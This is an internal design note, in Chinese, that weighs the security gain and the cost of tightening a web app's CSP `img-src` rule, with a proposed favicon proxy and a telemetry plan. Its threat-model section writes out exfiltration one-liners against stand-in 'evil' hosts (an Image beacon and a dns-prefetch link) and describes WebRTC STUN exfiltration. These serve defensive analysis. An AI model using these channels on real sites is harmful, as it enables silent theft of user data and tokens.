# CSP 下一跳：`img-src https:` 收益 / 成本建模（2026-12-08）

> 承接 `docs/CSP_ANTIABUSE_DESIGN.md` §5.5（P-6）。本文只做评估，**不改任何线上配置**。
> 结论先行：**现在不收窄 `img-src`**。收窄换来的安全收益很小（静默外泄通道仍在），却会直接打掉死链检测里「本机能打开」这条证据，违背已定的 D-2。
> favicon 同源代理**值得单独做**，但理由是隐私（书签域名不再交给第三方），不是 CSP。先用 Report-Only 加「按类别聚合」的遥测把 `img-src` 的真实消费者量出来，再决定。

---

## 一、现状：谁在用 `img-src https:`

生产主站 meta CSP 是 `img-src 'self' data: https:`（`build/plugins/securityHeaders.ts`）。分享页由 `share-ssr` 自带一份 CSP，是 `img-src 'self' data: https: http:`，比主站还宽，不在本文范围。

| # | 消费者 | 来源主机 | 发起位置 | 收窄后的影响 |
|---|---|---|---|---|
| I-1 | 书签 / 组 favicon | `api.xinac.net`（`FAVICON_PROVIDER_URL`） | `utils.ts` 的 `faviconUrl` → 卡片、组编辑、暂存栏、欢迎数据里的内联卡片 | 白名单加一个主机即可；或者改走同源代理 |
| I-2 | 组图片 | `<envId>.api.tcloudbasegateway.com/v1/storages/...` | `imageStorage.ts`、编辑器 `imageExtension.ts`（只接受组图片地址） | 白名单加 CloudBase 网关即可 |
| I-3 | **用户自填的图标 URL** | 任意 https 主机 | `BookmarkModal` / `ChildBookmarkEditModal` / `GroupEditModal` 的「图标 URL」输入框 | **会坏**：要么白名单放不下，要么只能走开放式图片代理 |
| I-4 | **笔记里的外链图片** | 任意 https 主机 | 只读组正文 `GroupCard.vue` 的 `v-html="safeNotesHtml"`。DOMPurify 放行 `img[src=https?]`；编辑器内会被 `imageExtension` 丢掉，但只读视图和分享只读态会渲染 | **会坏**，需要改为「点击加载」或代理 |
| I-5 | **死链「本机能打开」证据** | 书签所在站点自己的 `/favicon.ico` | `useDeadLinkChecker.ts` 的 `probeFaviconAlive`（§3.5.2） | **必然失效**：这条证据的意义就在于「用户自己的网络直连目标站」，代理之后测的是服务器的网络 |
| I-6 | 图标反色分析 | 同 I-1 / I-3 | `iconAnalyzer.ts`（`new Image()` 加载后在 canvas 上采样） | 跟随 I-1 / I-3 |
| I-7 | AI 附件图片压缩、拖拽占位图 | `data:` | `attachmentHelper.ts`、`useDragDrop.ts` | 不受影响（`data:` 在白名单里）。注意 `blob:` **现在就不在** `img-src` 里，见第七节 |

I-3、I-4、I-5 是「任意主机」类消费者，任何白名单都兜不住，成本主要来自它们。

## 二、收益：收窄后还剩哪些外泄通道

前提：主防线是 `script-src 'self' 'wasm-unsafe-eval'`，没有 `unsafe-inline`，笔记 HTML 经过 DOMPurify（禁 `style` / `script` / `svg` / `iframe` 等，URI 只放 `https?`）。要外泄，攻击者得先拿到脚本执行，这本身已经很难。下面讨论的是「失陷之后」还能把数据带出去的通道。

| 通道 | 受哪条 CSP 管 | 现在 | 收窄 `img-src` 后 | 是否静默 |
|---|---|---|---|---|
| `fetch` / XHR / `sendBeacon` / `<a ping>` / WebSocket | `connect-src` | 已收窄到白名单（12-01） | — | — |
| `new Image().src = 'https://evil/?d=…'` 以及 CSS `url()` | `img-src` | **开放** | 关闭 | 是 |
| 顶层导航 `location = …` / `window.open` | 无（`navigate-to` 未被任何浏览器实现） | 开放 | **仍开放** | 否，用户看得见跳转或弹窗 |
| 表单提交 | `form-action 'self'` | 已关 | — | — |
| WebRTC ICE / STUN（`RTCPeerConnection` 向攻击者的 STUN 服务器发包，数据编码在用户名里） | 无（Chrome 未实现 `webrtc` 指令） | 开放 | **仍开放** | **是** |
| DNS 预解析 `<link rel=dns-prefetch href=//<数据>.evil>` | 无 | 开放 | **仍开放** | **是**（带宽很小，但够送出令牌） |
| `<link rel=prefetch>` / `preload` | `default-src 'self'` | 已关 | — | — |
| `<iframe>` | `frame-src 'self'` | 已关 | — | — |

结论：收窄 `img-src` 只是关掉了**最顺手的一行代码**那条通道。WebRTC 和 DNS 预解析这两条静默通道不受任何 CSP 指令约束，对一个已经拿到脚本执行的攻击者来说多写十几行代码而已。

所以收益是「把外泄门槛从一行抬到十几行」，属于纵深防御里边际很低的一层。它挡得住复制粘贴式的利用，挡不住专门针对本站的攻击者。

## 三、成本

### 3.1 功能退化（硬成本）

1. **I-5 死链证据失效**：这和 D-2（2026-11-30 已定：「开代理 / 海外用户不能比原来更不准」）直接冲突。§3.6 规则表里 `edge.fail.local_alive` 这一格会永远走不到。受影响的是这几类书签：
   - 屏蔽 Cloudflare 出口的站点；
   - 境外视角下海外探针给不出结论的站点。

   这些书签会从「可用」退成「不确定」，境内视角下甚至可能退成「死链」，再进入重试和历史软化。目前**没有**不走 `img-src`、又能证明「用户自己能打开」的替代方案：
   - `connect-src` 已经收窄，`fetch` no-cors 这条路不能再开；
   - 扩展侧边栏里的 `host_permissions` 只有 `ulink.ren`，也帮不上。
2. **I-3 自填图标 URL**：只有三条路。
   - (a) 去掉这项功能，改成上传到组图片存储；
   - (b) 做开放式图片代理：这会变成一个代用户外呼任意 URL 的抓取器，需要鉴权、限流、大小上限、SSRF 黑名单，按 D-3 / D-4 的口径还得只对登录用户开放；
   - (c) 保存时一次性转存：本质上就是 (a) 的自动化版本。
3. **I-4 笔记外链图片**：要改成「占位 + 点击加载」，或者也走代理。分享只读态里访客看到的是别人的笔记，现在打开分享就会被第三方图片记下访客 IP。这个隐私问题和 CSP 无关，但改造时可以一起解决。

### 3.2 favicon 同源代理的工程成本

| 项 | 说明 |
|---|---|
| 新云函数（或并进 `check-link`） | 输入只收**域名**（不收完整 URL，避免变成开放代理），按优先级尝试：站点 `/favicon.ico` → 解析首页 `<link rel=icon>` → 兜底第三方；复用 `check-link` 的私网 IP 黑名单防 SSRF、限制重定向次数、限制响应大小（如 64KB） |
| **SVG 风险** | 同源返回的 SVG 一旦被用户直接打开（而不是放在 `<img>` 里），就会在 `ulink.ren` 源下执行脚本，等于自己造了一个存储型 XSS。必须满足其一：只返回位图（SVG 栅格化或直接拒绝），或者响应带 `Content-Security-Policy: sandbox; default-src 'none'` 加 `Content-Disposition: attachment` 加 `X-Content-Type-Options: nosniff` |
| 缓存层 | 服务端：按域名把结果缓存在云存储或数据库（建议 30 天，失败结果缓存 1 天防打爆）。浏览器：`Cache-Control: public, max-age=2592000`。SW：`build/pwa.ts` 的 `favicon-cache` 规则从 `api.xinac.net` 改成同源路径，旧缓存靠 `expiration` 自然淘汰 |
| PWA | 同源 GET 会被 SW 的 `navigate` 以外的规则接管，需要确认不被 `pages-cache` 误吃；workbox 预缓存不受影响 |
| 静态托管与函数路由 | 需要实测 CloudBase 网关能否对 HTTP 函数的响应做 CDN 缓存（**未验证**）。如果不能，每次未命中 SW 的请求都是一次函数调用 |
| 合规文案 | `docs/legal/third-party-sharing.md` 现在写的是「由浏览器客户端按域名发起」，改成服务端代理后要同步改；如果兜底第三方仍在，就写成「由服务端代为请求」 |
| 测试 | 函数单测（SSRF、SVG、超大响应、重定向环）；e2e 的 favicon 断言（mock 主机要换）；`check:prod` 加一个探测 |

粗估工作量与 CSP 设计的 P3（死链服务端化）相当，约 2–3 人日，不含 I-3 / I-4 的产品改造。

### 3.3 运行成本：量级公式

单价不在仓库里，也会随套餐变化，所以这里只给量级公式，单价从控制台账单取。

```
设 U  = 月活账号数，k = 人均设备数，D = 人均书签涉及的不同域名数（上限 500，SW favicon-cache 的 maxEntries），
   G  = 全站不同域名数，S = 单个图标平均字节，h_sw = SW 命中率（30 天内重复访问）。

浏览器 → 代理的请求数 / 月   R_fn  ≈ U · k · min(D, 500) · (1 − h_sw)        （冷启动月 h_sw≈0）
代理 → 源站的回源数 / 月     R_up  ≈ G · (30 天 / 服务端缓存 TTL) + 新增域名数
出网流量 / 月                B     ≈ R_fn · S
月成本                        C     ≈ R_fn · P_调用 + R_fn · t_avg · mem · P_GBs + B · P_出网 + R_up · P_外呼
```

举例（参数是假设，只用来感受量级）：U = 1,000，k = 1.5，D = 150，S = 4 KB，冷启动月：

- R_fn ≈ 22.5 万次；
- B ≈ 0.9 GB；
- 回源取决于 G，若 G ≈ 3 万，每月约 3 万次。

这个量级在 CloudBase 的常见套餐里大概率落在免费额度或很小的增量内。**真正的成本风险不在 favicon，而在 I-3 / I-4 如果走开放式代理**：图片体积可能是 favicon 的 100 倍，且可以被刷。

对照现状，这部分请求今天全部由 `api.xinac.net` 免费承担，代价是每个书签域名都发给了这个第三方，还多了一个单点故障（`faviconInitials()` 已经做了本地首字母降级）。

## 四、方案对比

| 方案 | 做法 | 安全收益 | 退化 | 成本 |
|---|---|---|---|---|
| **A 维持现状** | `img-src 'self' data: https:` | — | 无 | 0 |
| **B 只做 favicon 同源代理，`img-src` 不动** | §3.2 | 无（CSP 层面） | 无 | 2–3 人日 + 少量运行费 |
| **C B + 收窄 `img-src` 到白名单** | `img-src 'self' data: blob: https://*.api.tcloudbasegateway.com`；I-3 改上传，I-4 改点击加载，I-5 删掉 | 低（WebRTC / DNS 预解析仍在） | **I-5 证据消失（违背 D-2）**；自填图标 URL 功能变化 | B + I-3 / I-4 产品改造 3–5 人日 |
| **D 只收窄成「白名单 + 少数类别」** | 例如保留 `https:` 但把 I-1 / I-2 迁成同源，为将来做准备 | 0 | 无 | 同 B |

推荐 **A 加上第五节的测量**。B 作为独立的隐私改进按需立项。C 在出现下面任一触发条件之前不做。

**触发条件（任一满足再重评 C）**：

1. 出现过一次真实的脚本执行类漏洞（哪怕已修复），说明 `script-src` 这道主防线不再是「几乎不可能被突破」；
2. Chrome 实现了 `webrtc` 指令或类似能力，静默通道减少，收窄 `img-src` 的边际收益明显上升；
3. 找到不依赖 `img-src` 的「本机能打开」替代证据（例如扩展侧边栏获得可选 host 权限后由扩展代测），解除和 D-2 的冲突。

## 五、先测量：Report-Only + 按类别聚合

页内 `securitypolicyviolation` 监听（`src/lib/cspTelemetry.ts`）对 Report-Only 策略同样会触发（`disposition = 'report'`），所以不必改 meta CSP，就能量出收窄的真实影响：

1. **网关加一个 Report-Only 头**（「自定义域名 → Headers 设置」，动作选「仅不存在时添加」，同 `frame-ancestors` 的教训）：
   `Content-Security-Policy-Report-Only: img-src 'self' data: blob: https://*.api.tcloudbasegateway.com https://api.xinac.net`
2. **遥测先改成「按类别聚合」再开头**：现在是「指令 + 源」每会话报一次。对 `img-src` 来说，源就是用户书签的域名（I-3 / I-4 / I-5），逐个上报有两个问题：
   - 一个会话可能报出几十条，`report-error` 有全局 200 条 / 分钟的限流（F-13），会把真错误挤掉；
   - 等于把用户的书签域名列表送进 `error_logs`。

   改法：`img-src` 违规先按发起方归类再上报，每个会话每类只报一次计数，不带源。类别：
   - `favicon-provider`（I-1）；
   - `group-image`（I-2）；
   - `custom-icon`（I-3）；
   - `notes-image`（I-4）；
   - `deadlink-probe`（I-5，路径是 `/favicon.ico` 且由 `probeFaviconAlive` 发起，可以在发起前打一个标记）；
   - `other`。
3. **观察 7–14 天**。要看的是：
   - 每类违规占会话的比例；
   - `deadlink-probe` 违规里，有多少次对应的检测结论最终靠 `local_alive` 救回（需要死链侧同时计数）。

   如果 `local_alive` 救回率很低，D-2 的冲突就是名义上的，C 的退化成本随之下降。
4. 测完删掉网关头。

前置条件仍是 §5.3 的 `connect-src` 遥测已经稳定运行（没有新的漏报主机），避免两类违规混在一起难以判读。

## 六、待决策

| # | 问题 | 建议 |
|---|---|---|
| Q-1 | 是否为隐私单独立项 favicon 同源代理（方案 B）？ | 建议做，但排在 Edge 扩展 2.1 之后；做的时候顺带解决分享只读态里外链图片记录访客 IP 的问题 |
| Q-2 | 是否上第五节的测量？ | 建议上，成本是一次遥测改造加一个网关头 |
| Q-3 | 自填图标 URL（I-3）长期是否保留？ | 产品决定；如果将来要收窄 `img-src`，这是必须先回答的问题 |
| Q-4 | ~~是否修第七节的 `media-src` 缺口？~~ | 已修（2026-12-08） |

## 七、顺带发现：`blob:` 视频被现行 CSP 拦截（与 `img-src` 收窄无关，已存在）

现行策略没有 `media-src`，按规范回落到 `default-src 'self'`；而 `'self'` **不匹配** `blob:`（`blob:` / `data:` 必须显式列出）。下面两处用 `URL.createObjectURL(file)` 喂 `<video>`：

- `src/lib/ai/attachmentHelper.ts` 的 `readVideoDuration`；
- `src/lib/ai/videoDecompose.ts` 的抽帧。

2026-12-08 在 dev 服务器（下发与生产 meta 相同的 `default-src 'self'`、`img-src 'self' data: https:`）实测：`<video src=blob:…>` 触发 `media-src ← blob` 违规，`<img src=blob:…>` 触发 `img-src ← blob` 违规。

推论（未在线上复现）：

- 生产上读视频时长会走 300ms 超时兜底返回 0；
- 抽帧会拿不到帧。

两处都设计成「失败不阻断上传」，所以用户看不到报错。如果 `cspTelemetry` 在线上捕获过，`error_logs` 里应有 `component=csp`、内容含 `media-src ← blob` 的记录，可以先查日志确认。

修法：在 `build/plugins/securityHeaders.ts` 的生产与 dev 两份策略里加 `media-src 'self' blob:`。`blob:` URL 只能由本页脚本从本地 `File` 或 `Blob` 生成，不引入新的外部来源，也不是外泄通道。

**2026-12-08 已修**：
- 生产与 dev 两份策略都已加上这一指令，构建产物 `app.html` / `index.html` / `about.html` 的 meta CSP 已核对包含；
- 单测守卫在 `src/__tests__/infra/csp-connect.test.ts`；
- E2E 用例「CSP 放行 blob: 视频（media-src）」在 `e2e/app.spec.ts`。

`img-src` 仍不含 `blob:`（目前没有图片用 blob URL），这一点保持不变。
